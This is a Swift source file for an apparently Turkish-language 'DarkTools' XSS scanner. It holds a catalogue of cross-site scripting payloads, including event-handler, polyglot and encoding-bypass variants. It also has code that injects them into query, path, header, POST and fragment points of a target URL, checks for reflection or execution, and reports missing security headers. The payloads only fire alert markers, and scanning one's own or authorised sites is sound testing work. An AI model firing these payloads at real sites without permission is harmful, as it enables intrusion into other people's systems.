// Sources/XSSScanner.swift
import Foundation

// MARK: - Modeller

enum XSSStatus: String {
    case vulnerable = "ZAFİYET VAR"
    case encoded = "FİLTRELİ/ENCODE"
    case partial = "KISMİ YANSIMA"
    case clean = "YOK"
    case skipped = "ATLANDI (büyük yanıt)"
    case error = "HATA"
}

enum XSSInjectionPoint: String {
    case query = "Query"
    case path = "Path"
    case header = "Header"
    case body = "Body(POST)"
    case fragment = "DOM/Fragment"
    case stored = "Stored Kontrol"
}

struct XSSPayloadTemplate {
    let category: String
    let template: String
}

struct XSSFinding: Identifiable {
    let id = UUID()
    let testedURL: String
    let point: XSSInjectionPoint
    let parameter: String
    let category: String
    let payload: String
    let status: XSSStatus
    let snippet: String
    let httpStatus: Int?
    var method: String = "GET"
    var confirmedExecuted: Bool = false
}

struct XSSHeaderFinding: Identifiable {
    let id = UUID()
    let headerName: String
    let present: Bool
    let value: String?
    let risk: String
}

struct XSSHeaderReport {
    var items: [XSSHeaderFinding]
    var serverHeader: String?
    var cspValue: String?
}

struct XSSScanOptions {
    var testQuery = true
    var testPath = true
    var testHeaders = true
    var testPost = false
    var verifyExecution = false
    var verifyLimit = 10
    var trustSelfSigned = true
    var followRedirects = false
    var maxConcurrent = 5
    var maxBodyBytes = 3_000_000
    // Yeni seçenekler (sona eklendi, eski çağrılar bozulmaz):
    var domTest = false
    var domVerifyLimit = 8
    var storedTest = false
    var storedCheckURL: String = ""
    var manualCookie: String = ""
    var manualHeaders: [String: String] = [:]
}

// MARK: - Payload Kataloğu

enum XSSPayloadCatalog {
    static func templates() -> [XSSPayloadTemplate] {
        [
            .init(category: "Script Enjeksiyonu", template: "<script>alert('{TOKEN}')</script>"),
            .init(category: "Çift Tırnak Kaçışı", template: "\"><script>alert('{TOKEN}')</script>"),
            .init(category: "Tek Tırnak Kaçışı", template: "'><script>alert('{TOKEN}')</script>"),
            .init(category: "IMG onerror", template: "<img src=x onerror=alert('{TOKEN}')>"),
            .init(category: "SVG onload", template: "<svg onload=alert('{TOKEN}')>"),
            .init(category: "SVG/onload boşluksuz", template: "<svg/onload=alert('{TOKEN}')>"),
            .init(category: "BODY onload", template: "<body onload=alert('{TOKEN}')>"),
            .init(category: "Attr Event (çift tırnak)", template: "\" onmouseover=\"alert('{TOKEN}')"),
            .init(category: "Attr Event (tek tırnak)", template: "' onmouseover='alert('{TOKEN}')"),
            .init(category: "Autofocus/Onfocus", template: "<input autofocus onfocus=alert('{TOKEN}')>"),
            .init(category: "Details/Ontoggle", template: "<details open ontoggle=alert('{TOKEN}')>"),
            .init(category: "javascript: URI", template: "javascript:alert('{TOKEN}')"),
            .init(category: "Büyük/Küçük Harf", template: "<ScRiPt>alert('{TOKEN}')</sCriPt>"),
            .init(category: "Textarea Kaçışı", template: "</textarea><script>alert('{TOKEN}')</script>"),
            .init(category: "Style Kaçışı", template: "</style><script>alert('{TOKEN}')</script>"),
            .init(category: "Title Kaçışı", template: "</title><script>alert('{TOKEN}')</script>"),
            .init(category: "Iframe srcdoc", template: "<iframe srcdoc=\"<script>alert('{TOKEN}')</script>\">"),
            .init(category: "Meta Refresh", template: "<meta http-equiv=refresh content=\"0;url=javascript:alert('{TOKEN}')\">"),
            .init(category: "Backtick Literal", template: "`-alert('{TOKEN}')-`"),
            .init(category: "Unicode Bypass", template: "\\u003cscript\\u003ealert('{TOKEN}')\\u003c/script\\u003e"),
            .init(category: "Çift URL Encode", template: "%253Cscript%253Ealert('{TOKEN}')%253C/script%253E"),
            .init(category: "HTML Entity", template: "&lt;script&gt;alert('{TOKEN}')&lt;/script&gt;"),
            .init(category: "Polyglot", template: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert('{TOKEN}'))//"),
            .init(category: "Düz Marker (ham yansıma)", template: "{TOKEN}")
        ]
    }
}

// MARK: - Ağ Katmanı

final class XSSNetworkDelegate: NSObject, URLSessionDelegate, URLSessionTaskDelegate {
    let trustSelfSigned: Bool
    let followRedirects: Bool
    init(trustSelfSigned: Bool, followRedirects: Bool) {
        self.trustSelfSigned = trustSelfSigned
        self.followRedirects = followRedirects
    }
    func urlSession(_ session: URLSession, didReceive challenge: URLAuthenticationChallenge,
                     completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {
        if trustSelfSigned,
           challenge.protectionSpace.authenticationMethod == NSURLAuthenticationMethodServerTrust,
           let trust = challenge.protectionSpace.serverTrust {
            completionHandler(.useCredential, URLCredential(trust: trust))
        } else {
            completionHandler(.performDefaultHandling, nil)
        }
    }
    func urlSession(_ session: URLSession, task: URLSessionTask, willPerformHTTPRedirection response: HTTPURLResponse,
                     newRequest request: URLRequest, completionHandler: @escaping (URLRequest?) -> Void) {
        completionHandler(followRedirects ? request : nil)
    }
}

enum XSSRequester {

    private static func sanitizeHeaderValue(_ v: String) -> String {
        v.replacingOccurrences(of: "\r", with: "").replacingOccurrences(of: "\n", with: "")
    }

    static func test(url: URL, point: XSSInjectionPoint, label: String, category: String,
                      payload: String, token: String, session: URLSession,
                      extraHeaders: [String: String] = [:], authHeaders: [String: String] = [:],
                      maxBodyBytes: Int) async -> XSSFinding? {
        var request = URLRequest(url: url)
        request.timeoutInterval = 8
        request.httpMethod = "GET"
        request.setValue("Mozilla/5.0 (DarkTools-XSS-Scanner)", forHTTPHeaderField: "User-Agent")
        for (k, v) in authHeaders { request.setValue(sanitizeHeaderValue(v), forHTTPHeaderField: k) }
        for (k, v) in extraHeaders { request.setValue(sanitizeHeaderValue(v), forHTTPHeaderField: k) }

        do {
            let (data, response) = try await performRequest(request, session: session)
            let httpStatus = (response as? HTTPURLResponse)?.statusCode
            let (status, snippet) = analyzeBody(data: data, payload: payload, token: token, maxBodyBytes: maxBodyBytes)
            return XSSFinding(testedURL: url.absoluteString, point: point, parameter: label,
                               category: category, payload: payload, status: status,
                               snippet: snippet, httpStatus: httpStatus)
        } catch {
            if Task.isCancelled { return nil }
            return XSSFinding(testedURL: url.absoluteString, point: point, parameter: label,
                               category: category, payload: payload, status: .error,
                               snippet: error.localizedDescription, httpStatus: nil)
        }
    }

    static func testPost(url: URL, allParams: [String], targetParam: String, payload: String,
                          token: String, session: URLSession, authHeaders: [String: String] = [:],
                          maxBodyBytes: Int) async -> XSSFinding? {
        var bodyItems: [String] = []
        for p in allParams {
            let v = (p == targetParam) ? payload : "test"
            let ek = p.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? p
            let ev = v.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? v
            bodyItems.append("\(ek)=\(ev)")
        }
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.timeoutInterval = 8
        request.setValue("application/x-www-form-urlencoded", forHTTPHeaderField: "Content-Type")
        request.setValue("Mozilla/5.0 (DarkTools-XSS-Scanner)", forHTTPHeaderField: "User-Agent")
        for (k, v) in authHeaders { request.setValue(sanitizeHeaderValue(v), forHTTPHeaderField: k) }
        request.httpBody = bodyItems.joined(separator: "&").data(using: .utf8)

        do {
            let (data, response) = try await performRequest(request, session: session)
            let httpStatus = (response as? HTTPURLResponse)?.statusCode
            let (status, snippet) = analyzeBody(data: data, payload: payload, token: token, maxBodyBytes: maxBodyBytes)
            return XSSFinding(testedURL: url.absoluteString, point: .body, parameter: targetParam,
                               category: "POST Body", payload: payload, status: status,
                               snippet: snippet, httpStatus: httpStatus, method: "POST")
        } catch {
            if Task.isCancelled { return nil }
            return XSSFinding(testedURL: url.absoluteString, point: .body, parameter: targetParam,
                               category: "POST Body", payload: payload, status: .error,
                               snippet: error.localizedDescription, httpStatus: nil, method: "POST")
        }
    }

    private static func performRequest(_ request: URLRequest, session: URLSession, retries: Int = 2) async throws -> (Data, URLResponse) {
        var lastError: Error?
        var attempt = 0
        while attempt <= retries {
            do {
                return try await session.data(for: request)
            } catch {
                lastError = error
                if Task.isCancelled { throw error }
                if let ue = error as? URLError,
                   ue.code == .timedOut || ue.code == .networkConnectionLost || ue.code == .notConnectedToInternet {
                    attempt += 1
                    let backoff = Double(attempt) * 0.6
                    try? await Task.sleep(nanoseconds: UInt64(backoff * 1_000_000_000))
                    continue
                } else {
                    throw error
                }
            }
        }
        throw lastError ?? URLError(.unknown)
    }

    private static func analyzeBody(data: Data, payload: String, token: String, maxBodyBytes: Int) -> (XSSStatus, String) {
        if data.count > maxBodyBytes { return (.skipped, "") }
        let body = String(data: data, encoding: .utf8) ?? String(data: data, encoding: .isoLatin1) ?? ""
        if body.contains(payload) { return (.vulnerable, snippetAround(body: body, needle: payload)) }
        let enc = htmlEncode(payload)
        if body.contains(enc) { return (.encoded, snippetAround(body: body, needle: enc)) }
        if body.contains(token) { return (.partial, snippetAround(body: body, needle: token)) }
        return (.clean, "")
    }

    private static func htmlEncode(_ s: String) -> String {
        s.replacingOccurrences(of: "&", with: "&amp;")
         .replacingOccurrences(of: "<", with: "&lt;")
         .replacingOccurrences(of: ">", with: "&gt;")
         .replacingOccurrences(of: "\"", with: "&quot;")
         .replacingOccurrences(of: "'", with: "&#39;")
    }

    static func snippetAround(body: String, needle: String, context: Int = 40) -> String {
        guard let range = body.range(of: needle) else { return "" }
        let s = body.index(range.lowerBound, offsetBy: -context, limitedBy: body.startIndex) ?? body.startIndex
        let e = body.index(range.upperBound, offsetBy: context, limitedBy: body.endIndex) ?? body.endIndex
        return String(body[s..<e])
    }
}

// MARK: - Tarayıcı Motoru

@MainActor
final class XSSScanner: ObservableObject {
    @Published var results: [XSSFinding] = []
    @Published var isScanning = false
    @Published var completed = 0
    @Published var total = 0
    @Published var statusText = ""
    @Published var headerReport: XSSHeaderReport?
    @Published var wafBanner: String?

    private var currentTask: Task<Void, Never>?
    private let headerNames = ["User-Agent", "Referer", "X-Forwarded-For"]
    private let commonParams = [
        "q", "search", "s", "query", "text", "name", "id", "page",
        "url", "redirect", "next", "returnurl", "keyword", "term",
        "msg", "message", "comment", "input", "data", "val", "value"
    ]

    func cancel() {
        currentTask?.cancel()
        isScanning = false
        statusText = "İptal edildi"
    }

    func scan(rawInput: String, options: XSSScanOptions = XSSScanOptions(), customPayloads: [String] = []) {
        currentTask?.cancel()
        results = []
        completed = 0
        total = 0
        headerReport = nil
        wafBanner = nil
        isScanning = true
        statusText = "Hedef hazırlanıyor..."
        currentTask = Task { [weak self] in
            await self?.runScan(rawInput: rawInput, options: options, customPayloads: customPayloads)
        }
    }

    func buildReport() -> String {
        var lines: [String] = []
        lines.append("DarkTools XSS Tarama Raporu")
        lines.append("Tarih: \(Date())")
        lines.append("Toplam test: \(results.count)")
        lines.append("")
        if let hr = headerReport {
            lines.append("--- Güvenlik Başlıkları ---")
            for item in hr.items {
                lines.append("\(item.headerName): \(item.present ? (item.value ?? "var") : "YOK") -> \(item.risk)")
            }
            lines.append("")
        }
        if let waf = wafBanner {
            lines.append("--- WAF/Filtre Uyarısı ---")
            lines.append(waf)
            lines.append("")
        }
        lines.append("--- Bulgular ---")
        for f in results where f.status != .clean {
            let tag = f.confirmedExecuted ? " [GERÇEK ÇALIŞTI]" : ""
            lines.append("[\(f.status.rawValue)]\(tag) \(f.method) \(f.point.rawValue) param=\(f.parameter) kategori=\(f.category)")
            lines.append("  URL: \(f.testedURL)")
            lines.append("  Payload: \(f.payload)")
            if !f.snippet.isEmpty { lines.append("  Bağlam: \(f.snippet)") }
            lines.append("")
        }
        return lines.joined(separator: "\n")
    }

    private func normalizedURL(from rawInput: String) -> URL? {
        var s = rawInput.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !s.isEmpty else { return nil }
        if !s.lowercased().hasPrefix("http://") && !s.lowercased().hasPrefix("https://") {
            s = "http://" + s
        }
        return URL(string: s)
    }

    private func analyzeHeaders(_ headers: [AnyHashable: Any]) -> XSSHeaderReport {
        func val(_ name: String) -> String? {
            for (k, v) in headers {
                if let ks = k as? String, ks.caseInsensitiveCompare(name) == .orderedSame {
                    return v as? String
                }
            }
            return nil
        }
        var items: [XSSHeaderFinding] = []
        let csp = val("Content-Security-Policy")
        items.append(.init(headerName: "Content-Security-Policy", present: csp != nil, value: csp,
                            risk: csp == nil ? "CSP yok -> XSS etkisini sınırlayacak katman eksik" : "Mevcut, içeriği incele"))
        let xcto = val("X-Content-Type-Options")
        items.append(.init(headerName: "X-Content-Type-Options", present: xcto != nil, value: xcto,
                            risk: xcto == nil ? "MIME sniffing riski" : "OK"))
        let xfo = val("X-Frame-Options")
        items.append(.init(headerName: "X-Frame-Options", present: xfo != nil, value: xfo,
                            risk: xfo == nil ? "Clickjacking riski" : "OK"))
        let xxp = val("X-XSS-Protection")
        items.append(.init(headerName: "X-XSS-Protection", present: xxp != nil, value: xxp,
                            risk: xxp == nil ? "Eski tarayıcı koruması yok" : "Mevcut"))
        let hsts = val("Strict-Transport-Security")
        items.append(.init(headerName: "Strict-Transport-Security", present: hsts != nil, value: hsts,
                            risk: hsts == nil ? "HTTPS zorlaması yok" : "OK"))
        return XSSHeaderReport(items: items, serverHeader: val("Server"), cspValue: csp)
    }

    private func fetchBaseline(url: URL, session: URLSession, headers: [String: String]) async -> [AnyHashable: Any]? {
        var request = URLRequest(url: url)
        request.timeoutInterval = 8
        for (k, v) in headers { request.setValue(v, forHTTPHeaderField: k) }
        do {
            let (_, response) = try await session.data(for: request)
            return (response as? HTTPURLResponse)?.allHeaderFields
        } catch {
            return nil
        }
    }

    private func detectWaf() -> String? {
        let totalCount = results.count
        guard totalCount > 0 else { return nil }
        let blocked = results.filter { [403, 406, 429, 503].contains($0.httpStatus ?? 0) }.count
        let keywords = ["access denied", "blocked", "mod_security", "modsecurity", "waf",
                         "cloudflare", "incapsula", "sucuri", "request rejected", "forbidden"]
        let keywordHit = results.contains { f in keywords.contains { f.snippet.lowercased().contains($0) } }
        let ratio = Double(blocked) / Double(totalCount)
        if ratio > 0.3 || keywordHit {
            return "WAF/filtre şüphesi: \(blocked)/\(totalCount) istek engellendi gibi görünüyor." + (keywordHit ? " (anahtar kelime eşleşmesi bulundu)" : "")
        }
        return nil
    }

    /// DOM-tabanlı XSS: payload sunucuya hiç gitmez, URL fragment (#...) olarak
    /// doğrudan WKWebView'da açılır. Sayfanın JS'i location.hash'i güvensiz şekilde
    /// DOM'a yazıyorsa (innerHTML/document.write vb.) alert tetiklenir ve yakalanır.
    private func runDomTest(baseURL: URL, limit: Int, token: String) async {
        guard !Task.isCancelled, limit > 0 else { return }
        statusText = "DOM tabanlı XSS test ediliyor..."
        let domTemplates = Array(XSSPayloadCatalog.templates().prefix(limit))
        for t in domTemplates {
            if Task.isCancelled { break }
            let payload = t.template.replacingOccurrences(of: "{TOKEN}", with: token)
            guard var comps = URLComponents(url: baseURL, resolvingAgainstBaseURL: false) else { continue }
            comps.fragment = payload
            guard let url = comps.url else { continue }
            let verifier = XSSWebViewVerifier()
            let executed = await verifier.verifyExecution(url: url)
            let finding = XSSFinding(testedURL: url.absoluteString, point: .fragment, parameter: "(fragment)",
                                      category: t.category, payload: payload,
                                      status: executed ? .vulnerable : .clean,
                                      snippet: "", httpStatus: nil, method: "GET",
                                      confirmedExecuted: executed)
            results.append(finding)
            completed += 1
            total += 1
        }
    }

    /// Basit stored-XSS kontrolü: ana taramada payload gönderilen query/POST
    /// noktalarından birkaçını alıp, kullanıcının verdiği "görüntüleme" URL'sinde
    /// o payload'ın kalıcı olarak göründüğünü kontrol eder.
    private func runStoredTest(checkURLString: String, session: URLSession,
                                authHeaders: [String: String], maxBodyBytes: Int) async {
        guard !Task.isCancelled else { return }
        guard let checkURL = normalizedURL(from: checkURLString) else { return }
        statusText = "Stored XSS kontrol ediliyor..."
        let candidates = results.filter {
            ($0.status == .vulnerable || $0.status == .partial) && ($0.point == .query || $0.point == .body)
        }
        var seenPayloads = Set<String>()
        var unique: [XSSFinding] = []
        for c in candidates {
            if seenPayloads.contains(c.payload) { continue }
            seenPayloads.insert(c.payload)
            unique.append(c)
            if unique.count >= 5 { break }
        }
        for c in unique {
            if Task.isCancelled { break }
            var request = URLRequest(url: checkURL)
            request.timeoutInterval = 8
            for (k, v) in authHeaders { request.setValue(v, forHTTPHeaderField: k) }
            do {
                let (data, response) = try await session.data(for: request)
                if data.count > maxBodyBytes { continue }
                let httpStatus = (response as? HTTPURLResponse)?.statusCode
                let body = String(data: data, encoding: .utf8) ?? ""
                let found = body.contains(c.payload)
                let snippet = found ? XSSRequester.snippetAround(body: body, needle: c.payload) : ""
                let finding = XSSFinding(testedURL: checkURL.absoluteString, point: .stored, parameter: c.parameter,
                                          category: c.category, payload: c.payload,
                                          status: found ? .vulnerable : .clean,
                                          snippet: snippet, httpStatus: httpStatus, method: "GET")
                results.append(finding)
                completed += 1
                total += 1
            } catch {
                continue
            }
        }
    }

    private func runScan(rawInput: String, options: XSSScanOptions, customPayloads: [String]) async {
        guard let baseURL = normalizedURL(from: rawInput),
              let components = URLComponents(url: baseURL, resolvingAgainstBaseURL: false) else {
            statusText = "Geçersiz adres"
            isScanning = false
            return
        }

        let token = "xt" + String(UUID().uuidString.prefix(6)).lowercased()
        var templates = XSSPayloadCatalog.templates()
        for cp in customPayloads where !cp.trimmingCharacters(in: .whitespaces).isEmpty {
            templates.append(.init(category: "Özel Payload", template: cp.replacingOccurrences(of: "TOKEN", with: "{TOKEN}")))
        }

        var authHeaders: [String: String] = options.manualHeaders
        if !options.manualCookie.trimmingCharacters(in: .whitespaces).isEmpty {
            authHeaders["Cookie"] = options.manualCookie
        }

        let delegate = XSSNetworkDelegate(trustSelfSigned: options.trustSelfSigned, followRedirects: options.followRedirects)
        let session = URLSession(configuration: .ephemeral, delegate: delegate, delegateQueue: nil)

        if let headers = await fetchBaseline(url: baseURL, session: session, headers: authHeaders) {
            headerReport = analyzeHeaders(headers)
        }

        var queryParams: [String] = []
        if options.testQuery || options.testPost {
            queryParams = (components.queryItems?.map { $0.name }).flatMap { $0.isEmpty ? nil : $0 } ?? commonParams
        }

        enum JobKind { case query(String), post(String), path, header(String) }
        var jobs: [(kind: JobKind, tmpl: XSSPayloadTemplate)] = []
        for t in templates {
            if options.testQuery { for p in queryParams { jobs.append((.query(p), t)) } }
            if options.testPost { for p in queryParams { jobs.append((.post(p), t)) } }
            if options.testPath { jobs.append((.path, t)) }
            if options.testHeaders { for h in headerNames { jobs.append((.header(h), t)) } }
        }

        total = jobs.count
        statusText = "\(jobs.count) test yapılacak..."

        var idx = 0
        while idx < jobs.count {
            if Task.isCancelled { break }
            let slice = Array(jobs[idx..<min(idx + options.maxConcurrent, jobs.count)])
            await withTaskGroup(of: XSSFinding?.self) { group in
                for job in slice {
                    group.addTask { [components, queryParams, authHeaders] in
                        let payload = job.tmpl.template.replacingOccurrences(of: "{TOKEN}", with: token)
                        switch job.kind {
                        case .query(let param):
                            var comps = components
                            var items = comps.queryItems ?? []
                            if let i = items.firstIndex(where: { $0.name == param }) {
                                items[i] = URLQueryItem(name: param, value: payload)
                            } else {
                                items.append(URLQueryItem(name: param, value: payload))
                            }
                            comps.queryItems = items
                            guard let url = comps.url else { return nil }
                            return await XSSRequester.test(url: url, point: .query, label: param,
                                                            category: job.tmpl.category, payload: payload,
                                                            token: token, session: session,
                                                            authHeaders: authHeaders, maxBodyBytes: options.maxBodyBytes)
                        case .post(let param):
                            guard let url = components.url else { return nil }
                            return await XSSRequester.testPost(url: url, allParams: queryParams, targetParam: param,
                                                                payload: payload, token: token, session: session,
                                                                authHeaders: authHeaders, maxBodyBytes: options.maxBodyBytes)
                        case .path:
                            var comps = components
                            var allowed = CharacterSet.urlPathAllowed
                            allowed.insert(charactersIn: "%")
                            let encodedPayload = payload.addingPercentEncoding(withAllowedCharacters: allowed) ?? payload
                            let currentEncoded = comps.percentEncodedPath
                            let baseEncoded = currentEncoded.hasSuffix("/") ? currentEncoded : currentEncoded + "/"
                            comps.percentEncodedPath = baseEncoded + encodedPayload
                            guard let url = comps.url else { return nil }
                            return await XSSRequester.test(url: url, point: .path, label: "(path)",
                                                            category: job.tmpl.category, payload: payload,
                                                            token: token, session: session,
                                                            authHeaders: authHeaders, maxBodyBytes: options.maxBodyBytes)
                        case .header(let name):
                            guard let url = components.url else { return nil }
                            return await XSSRequester.test(url: url, point: .header, label: name,
                                                            category: job.tmpl.category, payload: payload,
                                                            token: token, session: session,
                                                            extraHeaders: [name: payload], authHeaders: authHeaders,
                                                            maxBodyBytes: options.maxBodyBytes)
                        }
                    }
                }
                for await finding in group {
                    if let f = finding { self.results.append(f) }
                    self.completed += 1
                }
            }
            idx += options.maxConcurrent
        }

        wafBanner = detectWaf()

        if options.verifyExecution && !Task.isCancelled {
            statusText = "Gerçek tarayıcıda doğrulanıyor..."
            let candidateIndices = results.indices.filter {
                results[$0].status == .vulnerable || results[$0].status == .partial
            }.prefix(options.verifyLimit)

            for i in candidateIndices {
                if Task.isCancelled { break }
                guard let url = URL(string: results[i].testedURL) else { continue }
                let verifier = XSSWebViewVerifier()
                let executed = await verifier.verifyExecution(url: url)
                var updated = results[i]
                updated.confirmedExecuted = executed
                results[i] = updated
            }
        }

        if options.domTest && !Task.isCancelled {
            await runDomTest(baseURL: baseURL, limit: options.domVerifyLimit, token: token)
        }

        if options.storedTest && !options.storedCheckURL.trimmingCharacters(in: .whitespaces).isEmpty && !Task.isCancelled {
            await runStoredTest(checkURLString: options.storedCheckURL, session: session,
                                 authHeaders: authHeaders, maxBodyBytes: options.maxBodyBytes)
        }

        isScanning = false
        statusText = Task.isCancelled ? "İptal edildi" : "Tamamlandı: \(results.count) sonuç"

        if !Task.isCancelled {
            let vulnCount = results.filter { $0.status == .vulnerable }.count
            let encCount = results.filter { $0.status == .encoded }.count
            let partCount = results.filter { $0.status == .partial }.count
            let confCount = results.filter { $0.confirmedExecuted }.count
            XSSHistoryStore.shared.add(target: rawInput, vulnerableCount: vulnCount, encodedCount: encCount,
                                        partialCount: partCount, confirmedCount: confCount, reportText: buildReport())
        }
    }
}
